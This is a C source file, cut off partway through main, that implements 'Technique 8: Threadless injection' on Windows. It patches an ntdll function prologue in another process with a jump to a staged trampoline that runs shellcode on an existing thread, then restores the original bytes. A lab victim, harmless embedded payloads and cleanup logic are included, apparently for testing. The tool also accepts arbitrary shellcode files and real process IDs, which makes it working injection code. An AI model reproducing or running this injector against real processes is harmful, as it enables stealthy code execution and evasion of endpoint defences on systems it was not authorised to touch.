/*
 * Technique 8: Threadless injection
 *
 *   OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ |
 *               PROCESS_QUERY_INFORMATION | SYNCHRONIZE)
 *   Resolve the remote ntdll!<function> address from the local export offset
 *   (default ntdll!NtDelayExecution, which the victim calls repeatedly).
 *   ReadProcessMemory -> back up the target function prologue and decode
 *   complete instructions until at least 14 bytes are covered.
 *   VirtualAllocEx (exec buffer) + WriteProcessMemory + VirtualProtectEx(RX):
 *     - trampoline: saves flags/volatile argument registers, checks a re-entry
 *       guard, calls the shellcode, writes a completion marker, restores the
 *       registers/flags, executes the copied original instructions, and jumps
 *       back to function + stolen_len.
 *   VirtualAllocEx (RW data buffer) for marker + re-entry guard.
 *   VirtualProtectEx(function, PAGE_EXECUTE_READWRITE) + WriteProcessMemory:
 *     - 14-byte absolute indirect jump to the trampoline, padded with NOPs to
 *       the decoded instruction boundary.
 *   Restore original function protection. Wait for the target to call the
 *   function naturally; the trampoline runs the payload on the existing
 *   thread. After the completion marker, restore the original prologue bytes
 *   and protection, verify the read-back, and free the staged buffers.
 *
 * No CreateRemoteThread, NtCreateThreadEx, RtlCreateUserThread, or APC.
 *
 * Test harness options:
 *   --pid <pid>           inject into an existing process instead of spawning a victim
 *   --payload <name>      embedded payload: print_message (default), create_temp_file, exit_error
 *   --shellcode <file>    inject raw shellcode from a file instead of an embedded payload
 *   --victim-wait <ms>    lifetime of the self-spawned victim process (default 20000)
 *   --timeout <ms>        wait for function call / payload completion (default 5000)
 *   --function <name>     ntdll export to patch (default NtDelayExecution)
 *   --victim-mode <mode>  victim mode for --victim or spawned victim: delay|sleep
 *   --keep-victim         leave a spawned victim running after the test
 *   --victim              internal mode: run victim for --victim-wait and exit
 */

#define _WIN32_WINNT 0x0601

#include <windows.h>
#include <winternl.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>
#include <stdint.h>

#include "embedded_shellcodes.h"

#define DEFAULT_VICTIM_WAIT_MS 20000
#define DEFAULT_TIMEOUT_MS      5000
#define PATCH_JUMP_LEN          14
#define MAX_PROLOGUE_BYTES      64
#define TRAMPOLINE_MAX          512
#define COMPLETION_MARKER       0x444E4854UL /* "THND" little-endian */
#define VICTIM_DELAY_MS         100

#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#endif

typedef NTSTATUS (NTAPI *pNtDelayExecution)(BOOLEAN Alertable, PLARGE_INTEGER DelayInterval);

typedef enum {
    VICTIM_MODE_DELAY = 0,
    VICTIM_MODE_SLEEP = 1
} VictimMode;

typedef struct {
    const char *name;
    const BYTE *data;
    DWORD       size;
} Payload;

typedef struct {
    int        valid;
    int        len;
    int        unsafe;
    int        rip_relative;
} InsnDecode;

static const Payload EMBEDDED_PAYLOADS[] = {
    { "print_message",    embed_print_message,    embed_print_message_len    },
    { "create_temp_file", embed_create_temp_file, embed_create_temp_file_len },
    { "exit_error",       embed_exit_error,       embed_exit_error_len       },
};

static const char *g_prog = "app.exe";

static void usage(void)
{
    fprintf(stderr,
        "usage: %s [--pid PID] [--payload print_message|create_temp_file|exit_error]\n"
        "       %*s [--shellcode FILE] [--victim-wait MS] [--timeout MS]\n"
        "       %*s [--function NAME] [--victim-mode delay|sleep] [--keep-victim]\n"
        "\n"
        "mechanism:\n"
        "  Threadless injection: back up the target's ntdll!<function> prologue and\n"
        "  overwrite it with a 14-byte absolute indirect jump to a staged trampoline\n"
        "  (complete instructions copied to the trampoline). The trampoline saves\n"
        "  flags/volatile argument registers, prevents re-entrancy with a guard,\n"
        "  calls the payload shellcode on the calling thread, writes a completion\n"
        "  marker, restores registers/flags, executes the stolen original instructions\n"
        "  and jumps back to function+stolen_len. No CreateRemoteThread or APC is used;\n"
        "  a normal call to the patched function triggers execution. Original bytes and\n"
        "  page protection are restored after the marker is observed.\n"
        "preconditions:\n"
        "  same-user running x64 process with access rights PROCESS_VM_OPERATION |\n"
        "  PROCESS_VM_WRITE | PROCESS_VM_READ | PROCESS_QUERY_INFORMATION | SYNCHRONIZE\n"
        "  (PROCESS_CREATE_THREAD is not requested). The target must frequently call\n"
        "  the chosen ntdll export (default NtDelayExecution; --function NAME selects\n"
        "  another export). Its prologue must decode into at least 14 bytes of safe,\n"
        "  position-independent instructions (no branch/call/ret/syscall and no\n"
        "  RIP-relative operand in the stolen span); unsupported prologues fail cleanly\n"
        "  without patching. The target's ntdll must match the injector's export offset.\n"
        "lab victim (test harness only, not a generic real target):\n"
        "  --victim-mode delay (default) loops calling ntdll!NtDelayExecution for 100 ms\n"
        "  per iteration; --victim-mode sleep loops calling kernel32!Sleep(100), which\n"
        "  reaches NtDelayExecution internally. The victim implements the repeated-call\n"
        "  precondition solely for deterministic lab tests.\n"
        "real target selection:\n"
        "  --pid PID [--function NAME]. Use an export the real target already calls often\n"
        "  (for example NtDelayExecution/NtWaitForSingleObject in a waiting process). The\n"
        "  injector validates the prologue, prints every decoded instruction and fails\n"
        "  gracefully if the precondition/prologue is unsuitable. If the function is not\n"
        "  called within --timeout, the patch is restored in cleanup. Use create_temp_file\n"
        "  to verify an existing --pid.\n"
        "cleanup:\n"
        "  original prologue bytes and original page protection are backed up before the\n"
        "  patch and restored after the completion marker; staged buffers are freed once\n"
        "  the trampoline is no longer executing. Spawned victims are terminated unless\n"
        "  --keep-victim is given. On timeout with no marker the injector restores the\n"
        "  prologue and avoids freeing the staged buffers while a target thread might\n"
        "  still be inside the trampoline (it reports this explicitly).\n",
        g_prog, (int)strlen(g_prog), "",
        (int)strlen(g_prog), "");
}

static ULONGLONG align_up_u64(ULONGLONG v, ULONGLONG a)
{
    return (v + a - 1) & ~(a - 1);
}

static void wide_to_narrow(const WCHAR *w, char *out, size_t out_size)
{
    if (!w || !out || out_size == 0) {
        return;
    }
    if (WideCharToMultiByte(CP_ACP, 0, w, -1, out, (int)out_size, NULL, NULL) == 0) {
        out[0] = '\0';
    }
    out[out_size - 1] = '\0';
}

static HANDLE duplicate_inheritable(HANDLE h)
{
    HANDLE dup = NULL;
    if (h == NULL || h == INVALID_HANDLE_VALUE) {
        return NULL;
    }
    if (!DuplicateHandle(GetCurrentProcess(), h, GetCurrentProcess(),
                         &dup, 0, TRUE, DUPLICATE_SAME_ACCESS)) {
        return NULL;
    }
    return dup;
}

static const WCHAR *victim_mode_name(VictimMode mode)
{
    return mode == VICTIM_MODE_SLEEP ? L"sleep" : L"delay";
}

static BOOL spawn_victim(DWORD wait_ms, VictimMode victim_mode, PROCESS_INFORMATION *pi)
{
    WCHAR exe[MAX_PATH];
    WCHAR cmdline[MAX_PATH + 192];
    STARTUPINFOW si;
    HANDLE h_in  = NULL;
    HANDLE h_out = NULL;
    HANDLE h_err = NULL;
    BOOL use_std = FALSE;
    BOOL ok;

    if (GetModuleFileNameW(NULL, exe, MAX_PATH) == 0) {
        fprintf(stderr, "[-] GetModuleFileNameW failed (error %lu)\n", GetLastError());
        return FALSE;
    }

    swprintf(cmdline, sizeof(cmdline) / sizeof(cmdline[0]),
             L"\"%ls\" --victim --victim-wait %lu --victim-mode %ls",
             exe, (unsigned long)wait_ms, victim_mode_name(victim_mode));

    h_in  = duplicate_inheritable(GetStdHandle(STD_INPUT_HANDLE));
    h_out = duplicate_inheritable(GetStdHandle(STD_OUTPUT_HANDLE));
    h_err = duplicate_inheritable(GetStdHandle(STD_ERROR_HANDLE));
    if (h_in != NULL && h_out != NULL && h_err != NULL) {
        use_std = TRUE;
    }

    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    if (use_std) {
        si.dwFlags    = STARTF_USESTDHANDLES;
        si.hStdInput  = h_in;
        si.hStdOutput = h_out;
        si.hStdError  = h_err;
    }

    ZeroMemory(pi, sizeof(*pi));
    ok = CreateProcessW(exe, cmdline, NULL, NULL, TRUE, 0, NULL, NULL, &si, pi);
    if (!ok) {
        fprintf(stderr, "[-] CreateProcessW failed (error %lu)\n", GetLastError());
    }

    if (h_in)  CloseHandle(h_in);
    if (h_out) CloseHandle(h_out);
    if (h_err) CloseHandle(h_err);

    return ok;
}

static int run_victim(DWORD wait_ms, VictimMode mode)
{
    ULONGLONG deadline = GetTickCount64() + (ULONGLONG)wait_ms;
    pNtDelayExecution p_delay = NULL;

    if (mode == VICTIM_MODE_DELAY) {
        HMODULE h_ntdll = GetModuleHandleW(L"ntdll.dll");
        if (h_ntdll) {
            p_delay = (pNtDelayExecution)(void *)GetProcAddress(h_ntdll, "NtDelayExecution");
        }
        if (!p_delay) {
            fprintf(stderr, "[-] victim could not resolve ntdll!NtDelayExecution\n");
            return 1;
        }
        printf("[*] victim mode=delay calling ntdll!NtDelayExecution every %u ms\n",
               (unsigned)VICTIM_DELAY_MS);
    } else {
        printf("[*] victim mode=sleep calling kernel32!Sleep(%u) (reaches NtDelayExecution)\n",
               (unsigned)VICTIM_DELAY_MS);
    }
    fflush(stdout);

    while (GetTickCount64() < deadline) {
        if (mode == VICTIM_MODE_DELAY) {
            LARGE_INTEGER rel;
            rel.QuadPart = -((LONGLONG)VICTIM_DELAY_MS * 10000LL);
            p_delay(FALSE, &rel);
        } else {
            Sleep(VICTIM_DELAY_MS);
        }
    }
    return 0;
}

static BYTE *read_file(const char *path, DWORD *size_out)
{
    FILE *f;
    long len;
    BYTE *buf;

    f = fopen(path, "rb");
    if (!f) {
        fprintf(stderr, "[-] cannot open shellcode file '%s'\n", path);
        return NULL;
    }
    if (fseek(f, 0, SEEK_END) != 0) {
        fclose(f);
        fprintf(stderr, "[-] fseek failed on '%s'\n", path);
        return NULL;
    }
    len = ftell(f);
    if (len <= 0) {
        fclose(f);
        fprintf(stderr, "[-] shellcode file '%s' is empty or unreadable\n", path);
        return NULL;
    }
    rewind(f);
    buf = (BYTE *)malloc((size_t)len);
    if (!buf) {
        fclose(f);
        fprintf(stderr, "[-] out of memory reading '%s'\n", path);
        return NULL;
    }
    if (fread(buf, 1, (size_t)len, f) != (size_t)len) {
        fclose(f);
        free(buf);
        fprintf(stderr, "[-] short read on '%s'\n", path);
        return NULL;
    }
    fclose(f);
    *size_out = (DWORD)len;
    return buf;
}

static BOOL find_remote_module_base(DWORD pid, const WCHAR *module_name,
                                    ULONGLONG *base_out, DWORD *size_out)
{
    HANDLE snap;
    MODULEENTRY32W me;
    BOOL more;

    snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);
    if (snap == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[-] module snapshot for pid %lu failed (error %lu)\n",
                (unsigned long)pid, GetLastError());
        return FALSE;
    }

    ZeroMemory(&me, sizeof(me));
    me.dwSize = sizeof(me);
    more = Module32FirstW(snap, &me);
    while (more) {
        if (_wcsicmp(me.szModule, module_name) == 0) {
            if (base_out) {
                *base_out = (ULONGLONG)(ULONG_PTR)me.modBaseAddr;
            }
            if (size_out) {
                *size_out = me.modBaseSize;
            }
            CloseHandle(snap);
            return TRUE;
        }
        more = Module32NextW(snap, &me);
    }
    CloseHandle(snap);
    return FALSE;
}

static BOOL resolve_remote_export_offset(const char *export_name,
                                         HMODULE *local_ntdll_out,
                                         ULONGLONG *offset_out)
{
    HMODULE local_base;
    FARPROC local_proc;

    local_base = GetModuleHandleW(L"ntdll.dll");
    if (!local_base) {
        fprintf(stderr, "[-] local ntdll.dll not found\n");
        return FALSE;
    }
    local_proc = GetProcAddress(local_base, export_name);
    if (!local_proc) {
        fprintf(stderr, "[-] local ntdll!%s not found\n", export_name);
        return FALSE;
    }
    if (local_ntdll_out) {
        *local_ntdll_out = local_base;
    }
    if (offset_out) {
        *offset_out = (ULONGLONG)((ULONG_PTR)local_proc - (ULONG_PTR)local_base);
    }
    return TRUE;
}

/* Return the total length of a ModRM byte plus optional SIB/displacement.
 * pos points at the ModRM byte. Returns 0 on truncation. */
static int modrm_total(const BYTE *code, size_t max, size_t pos, int *rip_rel)
{
    BYTE modrm, mod, rm;
    int total = 1;
    int sib_present = 0;
    BYTE sib_base = 0;

    if (pos >= max) {
        return 0;
    }
    modrm = code[pos];
    mod = (BYTE)(modrm >> 6);
    rm = (BYTE)(modrm & 7);

    if (mod != 3 && rm == 4) {
        if (pos + (size_t)total >= max) {
            return 0;
        }
        sib_base = (BYTE)(code[pos + (size_t)total] & 7);
        sib_present = 1;
        total++;
    }

    if (mod == 0) {
        if (!sib_present && rm == 5) {
            total += 4;
            if (rip_rel) {
                *rip_rel = 1;
            }
        } else if (sib_present && sib_base == 5) {
            total += 4;
        }
    } else if (mod == 1) {
        total += 1;
    } else if (mod == 2) {
        total += 4;
    }

    return total;
}

/* Minimal x86-64 length decoder for function prologues. It recognizes the
 * instruction families found in Windows/ntdll stubs and returns invalid for
 * anything it does not understand, so the caller fails cleanly. */
static InsnDecode decode_insn(const BYTE *code, size_t max)
{
    InsnDecode d;
    size_t i = 0;
    int opsize16 = 0;
    int addrsize32 = 0;
    int rex = 0;
    BYTE op;
    int has_modrm = 0;
    int imm = 0;
    int group_imm = 0; /* 1: F6 group, 2: F7 group */
    int two_byte = 0;
    size_t modrm_pos;
    int step;

    ZeroMemory(&d, sizeof(d));

    /* Prefixes */
    while (i < max && i < 15) {
        BYTE b = code[i];
        if (b == 0x66) {
            opsize16 = 1;
            i++;
            continue;
        }
        if (b == 0x67) {
            addrsize32 = 1;
            i++;
            continue;
        }
        if (b == 0xF0 || b == 0xF2 || b == 0xF3 ||
            b == 0x2E || b == 0x36 || b == 0x3E || b == 0x26 ||
            b == 0x64 || b == 0x65) {
            i++;
            continue;
        }
        if (b >= 0x40 && b <= 0x4F) {
            rex = b;
            i++;
            continue;
        }
        break;
    }
    (void)addrsize32; /* ntdll prologues don't use 32-bit addressing */

    if (i >= max || i >= 15) {
        return d;
    }
    op = code[i++];

    if (op == 0x0F) {
        two_byte = 1;
        if (i >= max) {
            return d;
        }
        op = code[i++];
        if (op == 0x38) {
            if (i >= max) {
                return d;
            }
            op = code[i++];
            has_modrm = 1;
        } else if (op == 0x3A) {
            if (i >= max) {
                return d;
            }
            op = code[i++];
            has_modrm = 1;
            imm = 1;
        } else if (op >= 0x80 && op <= 0x8F) {
            imm = 4;
            d.unsafe = 1;
        } else if (op == 0x05 || op == 0x0B || op == 0x34 || op == 0x35) {
            d.unsafe = 1;
        } else if (op == 0x30 || op == 0x31 || op == 0x32 || op == 0x33 ||
                   op == 0x77 || op == 0xA2 || op == 0xA8 || op == 0xA9 ||
                   op == 0xAA || op == 0x06 || op == 0x07 || op == 0x08 || op == 0x09 ||
                   op == 0x0E) {
            has_modrm = 0;
        } else {
            has_modrm = 1;
            if (op == 0x0F || op == 0x70 || op == 0x71 || op == 0x72 || op == 0x73 ||
                op == 0xA4 || op == 0xAC || op == 0xBA || op == 0xC2 || op == 0xC4 ||
                op == 0xC5 || op == 0xC6) {
                imm = 1;
            }
        }
    } else {
        /* One-byte opcodes */
        if (op >= 0x50 && op <= 0x5F) {
            /* push/pop reg */
        } else if (op == 0x90 || op == 0x98 || op == 0x99 || op == 0x9B ||
                   op == 0x9C || op == 0x9D || op == 0x9E || op == 0x9F ||
                   op == 0xC9 || op == 0xF4 || op == 0xF5 || op == 0xF8 ||
                   op == 0xF9 || op == 0xFA || op == 0xFB || op == 0xFC || op == 0xFD ||
                   op == 0xEC || op == 0xED || op == 0xEE || op == 0xEF ||
                   op == 0xCE || op == 0xCF || op == 0xD7 ||
                   op == 0x06 || op == 0x07 || op == 0x0E || op == 0x16 || op == 0x17 ||
                   op == 0x1E || op == 0x1F) {
            /* no operands */
        } else if (op == 0xC3 || op == 0xCB) {
            d.unsafe = 1; /* ret */
        } else if (op == 0xCC || op == 0xF1) {
            d.unsafe = 1; /* int3/int1 */
        } else if (op >= 0x70 && op <= 0x7F) {
            imm = 1;
            d.unsafe = 1; /* jcc */
        } else if (op >= 0xE0 && op <= 0xE3) {
            imm = 1;
            d.unsafe = 1; /* loop/jcxz */
        } else if (op == 0xE8 || op == 0xE9) {
            imm = 4;
            d.unsafe = 1; /* call/jmp rel32 */
        } else if (op == 0xEB) {
            imm = 1;
            d.unsafe = 1; /* jmp rel8 */
        } else if (op == 0xCD) {
            imm = 1;
            d.unsafe = 1; /* int imm8 */
        } else if (op == 0xC2 || op == 0xCA) {
            imm = 2;
            d.unsafe = 1; /* ret imm16 */
        } else if (op == 0x6A) {
            imm = 1;
        } else if (op == 0x68) {
            imm = opsize16 ? 2 : 4;
        } else if (op >= 0xB0 && op <= 0xB7) {
            imm = 1;
        } else if (op >= 0xB8 && op <= 0xBF) {
            imm = opsize16 ? 2 : ((rex & 8) ? 8 : 4);
        } else if (op == 0xA8) {
            imm = 1;
        } else if (op == 0xA9) {
            imm = opsize16 ? 2 : 4;
        } else if (op >= 0xA0 && op <= 0xA3) {
            imm = addrsize32 ? 4 : 8; /* moffs */
        } else if (op == 0xC8) {
            imm = 3; /* enter imm16, imm8 */
        } else if (op == 0xC6) {
            has_modrm = 1;
            imm = 1;
        } else if (op == 0xC7) {
            has_modrm = 1;
            imm = opsize16 ? 2 : 4;
        } else if (op == 0xF6 || op == 0xF7) {
            has_modrm = 1;
            group_imm = (op == 0xF6) ? 1 : 2;
        } else if (op == 0x80 || op == 0x82 || op == 0x83) {
            has_modrm = 1;
            imm = 1;
        } else if (op == 0x81) {
            has_modrm = 1;
            imm = opsize16 ? 2 : 4;
        } else if (op == 0x69) {
            has_modrm = 1;
            imm = opsize16 ? 2 : 4;
        } else if (op == 0x6B) {
            has_modrm = 1;
            imm = 1;
        } else if (op == 0xC0 || op == 0xC1) {
            has_modrm = 1;
            imm = 1;
        } else if (op == 0xFF) {
            has_modrm = 1;
        } else if (op == 0x63 || (op >= 0x84 && op <= 0x8B) ||
                   op == 0x8D || op == 0x8F || (op >= 0xD0 && op <= 0xD3) ||
                   (op >= 0xD8 && op <= 0xDF) || op == 0xFE) {
            has_modrm = 1;
        } else if ((op >= 0x04 && op <= 0x3D &&
                    (op & 7) == 4 && op != 0x0F) ||
                   (op >= 0x04 && op <= 0x3D &&
                    (op & 7) == 5)) {
            /* AL/eAX immediate forms: 04/05, 0C/0D, 14/15, 1C/1D, ... */
            if ((op & 1) == 0) {
                imm = 1;
            } else {
                imm = opsize16 ? 2 : 4;
            }
        } else if (op <= 0x3F && (op & 7) <= 3) {
            has_modrm = 1; /* add/or/adc/sbb/and/sub/xor/cmp r/m */
        } else {
            return d; /* unknown opcode */
        }
    }

    (void)two_byte;
    (void)rex;

    if (has_modrm) {
        int rip = 0;
        int mt;
        BYTE modrm;
        BYTE reg;
        if (i >= max) {
            return d;
        }
        modrm_pos = i;
        mt = modrm_total(code, max, modrm_pos, &rip);
        if (mt <= 0) {
            return d;
        }
        if (rip) {
            d.rip_relative = 1;
        }
        modrm = code[modrm_pos];
        reg = (BYTE)((modrm >> 3) & 7);
        if (group_imm == 1) {
            imm = (reg <= 1) ? 1 : 0;
        } else if (group_imm == 2) {
            imm = (reg <= 1) ? (opsize16 ? 2 : 4) : 0;
        }
        if (op == 0xFF && !two_byte) {
            if (reg == 2 || reg == 3 || reg == 4 || reg == 5) {
                d.unsafe = 1; /* indirect call/jmp */
            }
        }
        i += (size_t)mt;
    }

    i += (size_t)imm;
    if (i > max || i > 15) {
        return d;
    }
    step = (int)i;
    d.len = step;
    d.valid = 1;
    return d;
}

static size_t build_trampoline(BYTE *buf, size_t cap,
                               ULONGLONG shell_addr,
                               ULONGLONG marker_addr,
                               ULONGLONG guard_addr,
                               ULONGLONG return_addr,
                               const BYTE *stolen, size_t stolen_len)
{
    static const BYTE pushfq_b[]  = { 0x9C };
    static const BYTE push_rax[]  = { 0x50 };
    static const BYTE push_rcx[]  = { 0x51 };
    static const BYTE push_rdx[]  = { 0x52 };
    static const BYTE push_r8[]   = { 0x41, 0x50 };
    static const BYTE push_r9[]   = { 0x41, 0x51 };
    static const BYTE push_r10[]  = { 0x41, 0x52 };
    static const BYTE push_r11[]  = { 0x41, 0x53 };
    static const BYTE sub_rsp_8[] = { 0x48, 0x83, 0xEC, 0x08 };
    static const BYTE mov_rax[]   = { 0x48, 0xB8 };
    static const BYTE cmp_rax_0[] = { 0x83, 0x38, 0x00 };
    static const BYTE jne_rel32[] = { 0x0F, 0x85 };
    static const BYTE set_guard[] = { 0xC7, 0x00, 0x01, 0x00, 0x00, 0x00 };
    static const BYTE call_rax[]  = { 0xFF, 0xD0 };
    static const BYTE mov_rcx[]   = { 0x48, 0xB9 };
    static const BYTE mov_mrcx[]  = { 0xC7, 0x01 };
    static const BYTE clr_guard[] = { 0xC7, 0x00, 0x00, 0x00, 0x00, 0x00 };
    static const BYTE add_rsp_8[] = { 0x48, 0x83, 0xC4, 0x08 };
    static const BYTE pop_r11[]   = { 0x41, 0x5B };
    static const BYTE pop_r10[]   = { 0x41, 0x5A };
    static const BYTE pop_r9[]    = { 0x41, 0x59 };
    static const BYTE pop_r8[]    = { 0x41, 0x58 };
    static const BYTE pop_rdx[]   = { 0x5A };
    static const BYTE pop_rcx[]   = { 0x59 };
    static const BYTE pop_rax[]   = { 0x58 };
    static const BYTE popfq_b[]   = { 0x9D };
    static const BYTE jmp_ind[]   = { 0xFF, 0x25, 0x00, 0x00, 0x00, 0x00 };
    size_t off = 0;
    size_t jcc_disp_off;
    size_t skip_target;
    int32_t rel;
    int i;

    (void)cap;
#define EMIT(arr) do { memcpy(buf + off, (arr), sizeof(arr)); off += sizeof(arr); } while (0)

    EMIT(pushfq_b);
    EMIT(push_rax);
    EMIT(push_rcx);
    EMIT(push_rdx);
    EMIT(push_r8);
    EMIT(push_r9);
    EMIT(push_r10);
    EMIT(push_r11);
    EMIT(sub_rsp_8);

    /* rax = guard_addr; cmp dword ptr [rax], 0; jne skip_payload */
    EMIT(mov_rax);
    for (i = 0; i < 8; i++) {
        buf[off++] = (BYTE)((guard_addr >> (i * 8)) & 0xFF);
    }
    EMIT(cmp_rax_0);
    EMIT(jne_rel32);
    jcc_disp_off = off;
    buf[off++] = 0; buf[off++] = 0; buf[off++] = 0; buf[off++] = 0;

    /* guard = 1 */
    EMIT(set_guard);

    /* rax = shell_addr; call rax */
    EMIT(mov_rax);
    for (i = 0; i < 8; i++) {
        buf[off++] = (BYTE)((shell_addr >> (i * 8)) & 0xFF);
    }
    EMIT(call_rax);

    /* rcx = marker_addr; mov dword ptr [rcx], COMPLETION_MARKER */
    EMIT(mov_rcx);
    for (i = 0; i < 8; i++) {
        buf[off++] = (BYTE)((marker_addr >> (i * 8)) & 0xFF);
    }
    EMIT(mov_mrcx);
    buf[off++] = (BYTE)(COMPLETION_MARKER & 0xFF);
    buf[off++] = (BYTE)((COMPLETION_MARKER >> 8) & 0xFF);
    buf[off++] = (BYTE)((COMPLETION_MARKER >> 16) & 0xFF);
    buf[off++] = (BYTE)((COMPLETION_MARKER >> 24) & 0xFF);

    /* guard = 0 */
    EMIT(mov_rax);
    for (i = 0; i < 8; i++) {
        buf[off++] = (BYTE)((guard_addr >> (i * 8)) & 0xFF);
    }
    EMIT(clr_guard);

    /* skip_payload label */
    skip_target = off;
    rel = (int32_t)(skip_target - (jcc_disp_off + 4));
    buf[jcc_disp_off + 0] = (BYTE)(rel & 0xFF);
    buf[jcc_disp_off + 1] = (BYTE)((rel >> 8) & 0xFF);
    buf[jcc_disp_off + 2] = (BYTE)((rel >> 16) & 0xFF);
    buf[jcc_disp_off + 3] = (BYTE)((rel >> 24) & 0xFF);

    EMIT(add_rsp_8);
    EMIT(pop_r11);
    EMIT(pop_r10);
    EMIT(pop_r9);
    EMIT(pop_r8);
    EMIT(pop_rdx);
    EMIT(pop_rcx);
    EMIT(pop_rax);
    EMIT(popfq_b);

    /* Stolen original instructions */
    memcpy(buf + off, stolen, stolen_len);
    off += stolen_len;

    /* jmp qword ptr [rip+0]; dq return_addr */
    EMIT(jmp_ind);
    for (i = 0; i < 8; i++) {
        buf[off++] = (BYTE)((return_addr >> (i * 8)) & 0xFF);
    }

#undef EMIT
    return off;
}

static BOOL build_temp_file_path(WCHAR *path, size_t cch, DWORD pid)
{
    WCHAR temp_dir[MAX_PATH + 1];
    DWORD n = GetTempPathW(MAX_PATH, temp_dir);
    if (n == 0 || n >= MAX_PATH) {
        return FALSE;
    }
    swprintf(path, cch, L"%ls%lu.txt", temp_dir, (unsigned long)pid);
    return TRUE;
}

static BOOL wait_for_marker(HANDLE h_proc, LPVOID remote_marker,
                            DWORD timeout_ms, int *process_exited_out)
{
    ULONGLONG deadline = GetTickCount64() + (ULONGLONG)timeout_ms;

    for (;;) {
        DWORD marker = 0;
        SIZE_T rd = 0;
        if (ReadProcessMemory(h_proc, remote_marker, &marker, sizeof(marker), &rd) &&
            rd == sizeof(marker) && marker == COMPLETION_MARKER) {
            return TRUE;
        }
        if (WaitForSingleObject(h_proc, 0) == WAIT_OBJECT_0) {
            *process_exited_out = 1;
            return FALSE;
        }
        if (GetTickCount64() >= deadline) {
            return FALSE;
        }
        Sleep(5);
    }
}

int main(int argc, char **argv)
{
    DWORD target_pid    = 0;
    DWORD victim_wait   = DEFAULT_VICTIM_WAIT_MS;
    DWORD timeout_ms    = DEFAULT_TIMEOUT_MS;
    const char *payload_name = "print_message";
    const char *shellcode_path = NULL;
    const char *function_name = "NtDelayExecution";
    int keep_victim = 0;
    int victim_mode_arg = 0;
    VictimMode victim_mode = VICTIM_MODE_DELAY;

    const BYTE *sc = NULL;
    DWORD sc_size = 0;
    const char *sc_source = NULL;
    int sc_owned = 0;
    const char *result_check = NULL;

    PROCESS_INFORMATION pi;
    BOOL spawned = FALSE;
    int rc = 1;
    int i;

    HANDLE h_proc = NULL;
    ULONGLONG remote_ntdll_base = 0;
    DWORD remote_ntdll_size = 0;
    HMODULE local_ntdll = NULL;
    ULONGLONG export_offset = 0;
    ULONGLONG remote_function = 0;
    BYTE orig_prologue[MAX_PROLOGUE_BYTES];
    BYTE patch_bytes[MAX_PROLOGUE_BYTES];
    size_t patch_len = 0;

    LPVOID exec_buf = NULL;
    LPVOID data_buf = NULL;
    SIZE_T exec_buf_size = 0;
    SIZE_T data_buf_size = 0;
    BYTE *staged = NULL;
    SIZE_T staged_size = 0;
    BYTE trampoline[TRAMPOLINE_MAX];
    size_t tramp_len = 0;

    DWORD func_old_protect = 0;
    int patch_applied = 0;
    int patch_restored = 0;
    int marker_seen = 0;
    int process_exited = 0;
    DWORD process_code = 0;
    DWORD wait_res = 0;
    SIZE_T written = 0;

    ZeroMemory(&pi, sizeof(pi));
    ZeroMemory(orig_prologue, sizeof(orig_prologue));
    ZeroMemory(patch_bytes, sizeof(patch_bytes));

    for (i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--victim") == 0) {
            victim_mode_arg = 1;
        } else if (strcmp(argv[i], "--victim-wait") == 0 && i + 1 < argc) {
            victim_wait = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--victim-mode") == 0 && i + 1 < argc) {
            const char *m = argv[++i];
            if (strcmp(m, "delay") == 0) {
                victim_mode = VICTIM_MODE_DELAY;
            } else if (strcmp(m, "sleep") == 0) {
                victim_mode = VICTIM_MODE_SLEEP;
            } else {
                fprintf(stderr, "[-] unknown victim mode '%s' (try delay, sleep)\n", m);
                return 2;
            }
        } else if (strcmp(argv[i], "--pid") == 0 && i + 1 < argc) {
            target_pid = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--payload") == 0 && i + 1 < argc) {
            payload_name = argv[++i];
        } else if (strcmp(argv[i], "--shellcode") == 0 && i + 1 < argc) {
            shellcode_path = argv[++i];
        } else if (strcmp(argv[i], "--timeout") == 0 && i + 1 < argc) {
            timeout_ms = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--function") == 0 && i + 1 < argc) {
            function_name = argv[++i];
        } else if (strcmp(argv[i], "--keep-victim") == 0) {
            keep_victim = 1;
        } else if (strcmp(argv[i], "--help") == 0 || strcmp(argv[i], "-h") == 0) {
            usage();
            return 0;
        } else {
            fprintf(stderr, "[-] unknown or incomplete option: %s\n", argv[i]);
            usage();
            return 2;
        }
    }

    if (victim_mode_arg) {
        return run_victim(victim_wait, victim_mode);
    }

    setvbuf(stdout, NULL, _IONBF, 0);
    printf("[*] Technique 8: Threadless injection "
           "(ntdll function prologue patch -> trampoline -> payload -> original code)\n");
    printf("[*] required precondition: target repeatedly calls ntdll!%s, whose prologue"
           " decodes to >= %d bytes of safe position-independent instructions; no "
           "CreateRemoteThread/APC\n", function_name, PATCH_JUMP_LEN);

    /* Resolve payload */
    if (shellcode_path != NULL) {
        BYTE *file_buf = read_file(shellcode_path, &sc_size);
        if (!file_buf) {
            return 1;
        }
        sc = file_buf;
        sc_owned = 1;
        sc_source = shellcode_path;
        result_check = NULL;
    } else {
        for (i = 0; i < (int)(sizeof(EMBEDDED_PAYLOADS) / sizeof(EMBEDDED_PAYLOADS[0])); i++) {
            if (strcmp(payload_name, EMBEDDED_PAYLOADS[i].name) == 0) {
                sc = EMBEDDED_PAYLOADS[i].data;
                sc_size = EMBEDDED_PAYLOADS[i].size;
                sc_source = EMBEDDED_PAYLOADS[i].name;
                result_check = EMBEDDED_PAYLOADS[i].name;
                break;
            }
        }
        if (!sc) {
            fprintf(stderr, "[-] unknown embedded payload '%s' (try print_message, "
                            "create_temp_file, exit_error)\n", payload_name);
            return 2;
        }
    }
    printf("[+] payload: %s (%lu bytes)\n", sc_source, (unsigned long)sc_size);

    if (target_pid != 0 && result_check && strcmp(result_check, "exit_error") == 0) {
        fprintf(stderr, "[-] refusing to inject exit_error into existing --pid %lu; "
                        "exit_error is only allowed on a self-spawned victim\n",
                (unsigned long)target_pid);
        if (sc_owned) {
